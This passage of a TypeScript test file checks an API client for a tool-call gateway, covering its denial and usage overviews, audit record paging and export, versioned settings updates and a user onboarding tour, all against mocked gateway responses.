    expect([error.code, error.status]).toEqual(["internal", 502]);
  });

  it("fails with the gateway's error without the permission", async () => {
    gateway.answer(WOULD_BE_DENIALS, () => ({
      status: 403,
      body: { errors: [{ status: "403", code: "permission_missing", title: "Forbidden", detail: "No." }] },
    }));

    const error = await rejectionOf(serversClient().audit.wouldBeDenials());

    expect([error.code, error.status]).toEqual(["permission_missing", 403]);
  });
});

describe("overview", () => {
  const BASE = "/api/gateway/v1/overview";
  const SERVER_ID = "0193a000-0000-7001-8000-000000000001";
  const TOOL_ID = "0193a000-0000-7003-8000-000000000001";

  /** A `DenialsOverviewsDocument`. */
  const DENIALS = {
    data: {
      type: "denials-overviews",
      id: "org_acme",
      attributes: {
        from: "2026-11-25T00:00:00.000Z",
        to: "2026-12-02T00:00:00.000Z",
        calls: 4,
        people: 2,
        tools: 1,
        servers: 1,
        byReason: [{ reason: "permission_missing", calls: 4, people: 2 }],
        byServer: [{ serverId: SERVER_ID, serverName: "Jira", calls: 4, people: 2 }],
        byTool: [
          {
            toolId: TOOL_ID,
            toolName: "search",
            serverId: SERVER_ID,
            serverName: "Jira",
            calls: 4,
            people: 2,
          },
        ],
        hasMoreServers: false,
        hasMoreTools: false,
      },
    },
  };

  it("counts the denials of a range", async () => {
    gateway.answer(`${BASE}/denials`, () => ({ status: 200, body: DENIALS }));

    const overview = await serversClient().overview.denials({ from: "2026-11-25T00:00:00.000Z" });

    expect(overview).toEqual(DENIALS.data.attributes);
    expect(gateway.requests[0]?.url.searchParams.get("filter[from]")).toBe("2026-11-25T00:00:00.000Z");
    expect(gateway.requests[0]?.url.searchParams.has("filter[to]")).toBe(false);
  });

  it("counts the usage of a range", async () => {
    const attributes = {
      from: "2026-11-25T00:00:00.000Z",
      to: "2026-12-02T00:00:00.000Z",
      calls: 9,
      people: 3,
      denied: 1,
      observed: 2,
      servers: 1,
      virtualServers: 0,
      byServer: [{ serverId: SERVER_ID, serverName: null, calls: 9, people: 3, denied: 1, observed: 2 }],
      byVirtualServer: [],
      hasMoreServers: false,
      hasMoreVirtualServers: false,
    };
    gateway.answer(`${BASE}/usage`, () => ({
      status: 200,
      body: { data: { type: "usage-overviews", id: "org_acme", attributes } },
    }));

    const overview = await serversClient().overview.usage({ to: "2026-12-02T00:00:00.000Z" });

    expect(overview).toEqual(attributes);
    expect(gateway.requests[0]?.url.searchParams.get("filter[to]")).toBe("2026-12-02T00:00:00.000Z");
  });

  it("reads what waits and what is stopped, with the parts the caller may not see as null", async () => {
    const pending = {
      approvals: {
        servers: { count: 2, oldestCreatedAt: "2026-12-01T08:00:00.000Z" },
        tools: { count: 0, oldestCreatedAt: null },
      },
      reidentifications: null,
    };
    const stopped = {
      killSwitches: null,
      blockedServers: { count: 1, latest: [{ serverId: SERVER_ID, serverName: "Jira" }] },
    };
    gateway.answer(`${BASE}/pending`, () => ({
      status: 200,
      body: { data: { type: "pending-overviews", id: "org_acme", attributes: pending } },
    }));
    gateway.answer(`${BASE}/stopped`, () => ({
      status: 200,
      body: { data: { type: "stopped-overviews", id: "org_acme", attributes: stopped } },
    }));

    expect(await serversClient().overview.pending()).toEqual(pending);
    expect(await serversClient().overview.stopped()).toEqual(stopped);
  });

  it.each([
    ["another type", { data: { ...DENIALS.data, type: "usage-overviews" } }],
    [
      "a missing list",
      { data: { ...DENIALS.data, attributes: { ...DENIALS.data.attributes, byTool: null } } },
    ],
    [
      "a missing total",
      { data: { ...DENIALS.data, attributes: { byReason: [], byServer: [], byTool: [] } } },
    ],
    [
      "a count as text",
      { data: { ...DENIALS.data, attributes: { ...DENIALS.data.attributes, calls: "four" } } },
    ],
    [
      "a null group",
      { data: { ...DENIALS.data, attributes: { ...DENIALS.data.attributes, byTool: [null] } } },
    ],
    ["no id", { data: { ...DENIALS.data, id: null } }],
    ["a null body", null],
  ])("refuses an answer with %s", async (_, body) => {
    gateway.answer(`${BASE}/denials`, () => ({ status: 200, body }));

    const error = await rejectionOf(serversClient().overview.denials());

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });

  it("fails with the gateway's error without the permission", async () => {
    gateway.answer(`${BASE}/usage`, () => ({
      status: 403,
      body: { errors: [{ status: "403", code: "permission_missing", title: "Forbidden", detail: "No." }] },
    }));

    const error = await rejectionOf(serversClient().overview.usage());

    expect([error.code, error.status]).toEqual(["permission_missing", 403]);
  });
});

describe("auditRecords", () => {
  /** The paths of the audit records resource. */
  const AUDIT_RECORDS = "/api/gateway/v1/audit-records";
  const RECORD_ID = "0193a000-0000-7008-8000-000000000001";
  const VIRTUAL_SERVER_ID = "0193a000-0000-7002-8000-000000000001";
  const SERVER_ID = "0193a000-0000-7001-8000-000000000001";
  const TOOL_ID = "0193a000-0000-7003-8000-000000000002";
  const PSEUDONYM = "psn_01kbx2b7a0q9m4ngr5y8h3c6zt";

  /** An `audit-records` resource object as the gateway answers it: a call denied for a missing grant. */
  const RECORD_RESOURCE = {
    type: "audit-records",
    id: RECORD_ID,
    attributes: {
      tenantId: "ten_A1",
      startedAt: "2026-12-02T08:00:00.000Z",
      finishedAt: "2026-12-02T08:00:00.012Z",
      principalType: "user",
      principal: PSEUDONYM,
      client: "Client 2",
      method: "tools/call",
      itemType: "tool",
      exposedName: "jira__search",
      upstreamName: "search",
      definitionHash: "sha256:abc",
      decision: "denied",
      reason: "permission_missing",
      permission: "gateway/tool#call",
      credentialKind: null,
      outcome: "denied",
      errorCode: -31001,
      isUpstreamError: false,
      rounds: 1,
      inputRequests: [],
      durationMs: 12,
      upstreamDurationMs: null,
      requestBytes: 120,
      responseBytes: null,
      explanation: {
        rule: "permission_missing",
        permission: "gateway/tool#call",
        summary: "Denied: the caller lacks gateway/tool#call on the item.",
        nextStep: "Grant the permission.",
      },
    },
    relationships: {
      virtualServer: { data: { type: "virtual-servers", id: VIRTUAL_SERVER_ID } },
      server: { data: { type: "servers", id: SERVER_ID } },
      tool: { data: { type: "tools", id: TOOL_ID } },
      prompt: { data: null },
    },
  };

  it("reads a page with the filters and the cursor of the next one", async () => {
    gateway.answer(AUDIT_RECORDS, () => ({
      status: 200,
      body: {
        data: [RECORD_RESOURCE],
        links: { next: `${AUDIT_RECORDS}?page%5Bafter%5D=cursor-2`, prev: null },
      },
    }));

    const page = await serversClient().auditRecords.page({
      filter: {
        from: "2026-12-01T00:00:00Z",
        decision: ["denied", "observed"],
        tool: [TOOL_ID],
        principal: [PSEUDONYM],
        client: ["Client 2"],
      },
      sort: "startedAt",
    });

    expect(page.items[0]).toMatchObject({
      id: RECORD_ID,
      principal: PSEUDONYM,
      client: "Client 2",
      decision: "denied",
      virtualServerId: VIRTUAL_SERVER_ID,
      serverId: SERVER_ID,
      toolId: TOOL_ID,
      promptId: null,
      explanation: { rule: "permission_missing" },
    });
    expect(page.after).toBe("cursor-2");
    const query = gateway.requests[0]?.url.searchParams;
    expect(query?.get("filter[from]")).toBe("2026-12-01T00:00:00Z");
    expect(query?.get("filter[decision]")).toBe("denied,observed");
    expect(query?.get("filter[tool]")).toBe(TOOL_ID);
    expect(query?.get("filter[principal]")).toBe(PSEUDONYM);
    expect(query?.get("filter[client]")).toBe("Client 2");
    expect(query?.get("sort")).toBe("startedAt");
  });

  it("reads one record with the explanation of its decision", async () => {
    gateway.answer(`${AUDIT_RECORDS}/${RECORD_ID}`, () => ({ status: 200, body: { data: RECORD_RESOURCE } }));

    const record = await serversClient().auditRecords.get(RECORD_ID);

    expect(record.explanation).toMatchObject({
      rule: "permission_missing",
      nextStep: "Grant the permission.",
    });
  });

  it("refuses an id that is not an audit record's before sending anything", async () => {
    const error = await rejectionOf(serversClient().auditRecords.get("aud_01kbx2b7a0q9m4ngr5y8h3c6zt"));

    expect(error.code).toBe("bad_request");
    expect(gateway.requests).toHaveLength(0);
  });

  it("refuses a record whose client is not a label", async () => {
    gateway.answer(`${AUDIT_RECORDS}/${RECORD_ID}`, () => ({
      status: 200,
      body: { data: { ...RECORD_RESOURCE, attributes: { ...RECORD_RESOURCE.attributes, client: 2 } } },
    }));

    const error = await rejectionOf(serversClient().auditRecords.get(RECORD_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses a record whose decision it does not know", async () => {
    gateway.answer(`${AUDIT_RECORDS}/${RECORD_ID}`, () => ({
      status: 200,
      body: {
        data: { ...RECORD_RESOURCE, attributes: { ...RECORD_RESOURCE.attributes, decision: "maybe" } },
      },
    }));

    const error = await rejectionOf(serversClient().auditRecords.get(RECORD_ID));

    expect(error.code).toBe("internal");
  });

  it("streams an export as JSON lines with the format and the range", async () => {
    gateway.answer(`${AUDIT_RECORDS}/export`, () => ({
      status: 200,
      body: '{"id":"aud_1"}\n{"id":"aud_2"}\n',
      headers: { "content-type": "application/x-ndjson" },
    }));

    const stream = await serversClient().auditRecords.exportRecords({
      format: "ocsf",
      filter: { from: "2026-12-01T00:00:00Z", to: "2026-12-02T00:00:00Z", decision: ["denied"] },
    });

    expect(await new Response(stream).text()).toBe('{"id":"aud_1"}\n{"id":"aud_2"}\n');
    const request = gateway.requests[0];
    expect(request?.headers.accept).toBe("application/x-ndjson");
    expect(request?.url.searchParams.get("format")).toBe("ocsf");
    expect(request?.url.searchParams.get("filter[from]")).toBe("2026-12-01T00:00:00Z");
    expect(request?.url.searchParams.get("filter[to]")).toBe("2026-12-02T00:00:00Z");
    expect(request?.url.searchParams.get("filter[decision]")).toBe("denied");
  });

  it("fails with the gateway's error when an export is refused", async () => {
    gateway.answer(`${AUDIT_RECORDS}/export`, () => ({
      status: 400,
      body: { errors: [{ status: "400", code: "invalid_request", title: "Bad Request" }] },
    }));

    const error = await rejectionOf(
      serversClient().auditRecords.exportRecords({ filter: { from: "2026-12-01T00:00:00Z" } }),
    );

    expect([error.code, error.status]).toEqual(["invalid_request", 400]);
  });
});

describe("settings", () => {
  const TENANT_ID = "0193a000-0000-7000-8000-000000000001";
  const CHANGE_ID = "0193a000-0000-7000-8000-000000000002";
  const SETTINGS = "/api/gateway/v1/settings";
  const CHANGES = "/api/gateway/v1/setting-changes";
  const resource = (isSecondApproverRequired: boolean) => ({
    type: "settings",
    id: TENANT_ID,
    attributes: { isSecondApproverRequired },
  });
  const CHANGE = {
    type: "setting-changes",
    id: CHANGE_ID,
    attributes: {
      setting: "isSecondApproverRequired",
      previousValue: false,
      newValue: true,
      changedBy: { type: "user", id: TENANT_ID },
      changedAt: "2026-12-23T08:00:00.000Z",
    },
  };

  it("reads the settings with their version and how many people approve", async () => {
    gateway.answer(SETTINGS, () => ({
      status: 200,
      body: { data: resource(false), meta: { serverApprovers: "one" } },
      headers: { etag: '"v1"' },
    }));

    expect(await serversClient().settings.get()).toEqual({
      id: TENANT_ID,
      isSecondApproverRequired: false,
      etag: '"v1"',
      serverApprovers: "one",
    });
  });

  it.each([
    ["no meta", { data: resource(false) }, { etag: '"v1"' }],
    ["no ETag", { data: resource(false), meta: { serverApprovers: "one" } }, {}],
    ["another type", { data: { ...resource(false), type: "servers" }, meta: {} }, { etag: '"v1"' }],
  ])("refuses an answer with %s", async (_, body, headers) => {
    gateway.answer(SETTINGS, () => ({ status: 200, body, headers }));

    const error = await rejectionOf(serversClient().settings.get());

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });

  it("changes the rule based on the version read", async () => {
    let sent: { method: string; ifMatch: string | undefined; body: unknown } | undefined;
    gateway.answer(SETTINGS, (request) => {
      const ifMatch = request.headers["if-match"];
      sent = { method: request.method, ifMatch: String(ifMatch), body: JSON.parse(request.body) };
      return { status: 200, body: { data: resource(true) }, headers: { etag: '"v2"' } };
    });

    const settings = await serversClient().settings.update(
      TENANT_ID,
      { isSecondApproverRequired: true },
      { ifMatch: '"v1"' },
    );

    expect(settings).toMatchObject({ isSecondApproverRequired: true, etag: '"v2"' });
    expect(sent).toEqual({ method: "PATCH", ifMatch: '"v1"', body: { data: resource(true) } });
  });

  it("fails with the gateway's error without the permission", async () => {
    gateway.answer(SETTINGS, () => ({
      status: 403,
      body: { errors: [{ status: "403", code: "permission_missing", title: "Forbidden", detail: "No." }] },
    }));

    const error = await rejectionOf(
      serversClient().settings.update(TENANT_ID, { isSecondApproverRequired: false }, { ifMatch: '"v1"' }),
    );

    expect([error.code, error.status]).toEqual(["permission_missing", 403]);
  });

  it("reads a page of the changes", async () => {
    gateway.answer(CHANGES, () => ({
      status: 200,
      body: { data: [CHANGE], links: { next: `${CHANGES}?page%5Bafter%5D=cursor-2`, prev: null } },
    }));

    const page = await serversClient().settings.changes.page({ sort: "changedAt" });

    expect(page.items).toEqual([{ id: CHANGE_ID, ...CHANGE.attributes }]);
    expect(page.after).toBe("cursor-2");
    expect(gateway.requests[0]?.url.searchParams.get("sort")).toBe("changedAt");
  });
});

describe("tour", () => {
  const TOUR = "/api/gateway/v1/me/tour";
  const USER_ID = "0193a000-0000-7000-8000-000000000001";
  const place = { status: "running", focus: "general", step: "call", call: "none" } as const;

  it("reads how far the caller got, also when they never started", async () => {
    const attributes = { status: "not_started", focus: null, step: null, call: "none" };
    gateway.answer(TOUR, () => ({
      status: 200,
      body: { data: { type: "tours", id: USER_ID, attributes } },
      headers: { etag: '"v1"' },
    }));

    expect(await serversClient().tour.get()).toEqual({ id: USER_ID, ...attributes, etag: '"v1"' });
  });

  it("stores where the caller stands, based on the version read", async () => {
    let sent: { method: string; ifMatch: string | undefined; body: unknown } | undefined;
    gateway.answer(TOUR, (request) => {
      sent = {
        method: request.method,
        ifMatch: String(request.headers["if-match"]),
        body: JSON.parse(request.body),
      };
      return {
        status: 200,
        body: { data: { type: "tours", id: USER_ID, attributes: place } },
        headers: { etag: '"v2"' },
      };
    });

    const tour = await serversClient().tour.update(USER_ID, place, { ifMatch: '"v1"' });

    expect(tour).toEqual({ id: USER_ID, ...place, etag: '"v2"' });
    expect(sent).toEqual({
      method: "PATCH",
      ifMatch: '"v1"',
      body: { data: { type: "tours", id: USER_ID, attributes: place } },
    });
  });

  it("refuses an answer with a step the tour does not have", async () => {
    gateway.answer(TOUR, () => ({
      status: 200,
      body: { data: { type: "tours", id: USER_ID, attributes: { ...place, step: "sales" } } },
      headers: { etag: '"v1"' },
    }));

    const error = await rejectionOf(serversClient().tour.get());

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });
});
